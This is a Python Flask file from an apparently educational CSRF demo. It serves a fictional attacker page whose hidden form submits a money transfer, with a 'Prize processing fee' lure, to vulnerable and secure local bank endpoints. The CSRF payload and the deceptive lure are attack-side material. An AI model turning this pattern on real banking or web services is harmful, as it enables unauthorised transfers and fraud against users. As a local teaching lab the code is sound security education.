"""Attacker page for the CSRF demo (fictional). It sets NO cookies and has no login.

It only hosts a form that points at the bank. The victim's own browser attaches
the bank's cookie when the victim clicks the button.
"""

from flask import Flask
from flask import render_template

app = Flask(__name__)

# Where the hidden form sends the money (charlie plays the attacker)
PAYLOAD = {
    "recipient": "BW-1003",
    "amount": "100",
    "note": "Prize processing fee",
}
TARGETS = [
    {"mode": "vulnerable", "url": "http://127.0.0.1:5000/transfer"},
    {"mode": "secure", "url": "http://127.0.0.1:5001/transfer"},
]


@app.route("/")
def index():
    return render_template("index.html", payload=PAYLOAD, targets=TARGETS)


@app.after_request
def no_cookies(response):
    response.headers.pop(
        "Set-Cookie", None
    )  # belt and braces: never set a cookie
    return response
